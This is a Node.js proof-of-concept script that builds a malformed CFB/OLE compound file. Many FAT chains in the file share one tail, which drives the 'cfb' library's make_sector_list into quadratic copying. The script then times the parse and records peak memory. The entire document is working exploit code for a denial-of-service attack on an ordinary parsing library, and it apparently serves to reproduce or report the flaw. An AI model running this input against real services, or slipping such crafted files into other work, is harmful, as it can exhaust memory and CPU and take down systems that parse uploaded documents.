// PoC: cfb make_sector_list resets `seen` per chain, so many head sectors that all
// point into one shared tail get the tail copied once per head (quadratic Buffer.concat).
const CFB = require(process.argv[2]); const n = Number(process.argv[3] || 1024); // total sectors after header
const ssz = 512, perFat = ssz / 4, nFat = Math.ceil(n / perFat);
const file = Buffer.alloc(512 + n * ssz);
Buffer.from('D0CF11E0A1B11AE1', 'hex').copy(file, 0);
file.writeUInt16LE(0x3E, 24); file.writeUInt16LE(3, 26); file.writeUInt16LE(0xFFFE, 28);
file.writeUInt16LE(9, 30); file.writeUInt16LE(6, 32);
file.writeInt32LE(nFat, 44);            // number of FAT sectors
const dirStart = nFat; file.writeInt32LE(dirStart, 48);
file.writeInt32LE(4096, 56); file.writeInt32LE(-2, 60); file.writeInt32LE(0, 64);
file.writeInt32LE(-2, 68); file.writeInt32LE(0, 72);
for (let i = 0; i < 109; i++) file.writeInt32LE(i < nFat ? i : -1, 76 + i * 4);
const L = Math.floor((n - nFat) / 2);    // tail length; the rest are heads
const fat = (idx, val) => file.writeInt32LE(val, 512 + Math.floor(idx / perFat) * ssz + (idx % perFat) * 4);
for (let i = 0; i < nFat; i++) fat(i, -3);
for (let i = 0; i < L; i++) fat(dirStart + i, i === L - 1 ? -2 : dirStart + i + 1);
for (let h = dirStart + L; h < n; h++) fat(h, dirStart);
const t0 = Date.now(); let peak = 0; const iv = setInterval(() => { peak = Math.max(peak, process.memoryUsage().arrayBuffers); }, 2);
let r; try { CFB.read(file, { type: 'buffer' }); r = 'ok'; } catch (e) { r = 'err: ' + e.message.slice(0, 60); }
clearInterval(iv); peak = Math.max(peak, process.memoryUsage().arrayBuffers);
console.log(JSON.stringify({ inputKB: file.length / 1024, tailSectors: L, heads: n - nFat - L, result: r, ms: Date.now() - t0, peakArrayBuffersMB: Math.round(peak / 1048576), theoreticalCopiesMB: Math.round((n - nFat - L) * (L + 1) * ssz / 1048576) }));
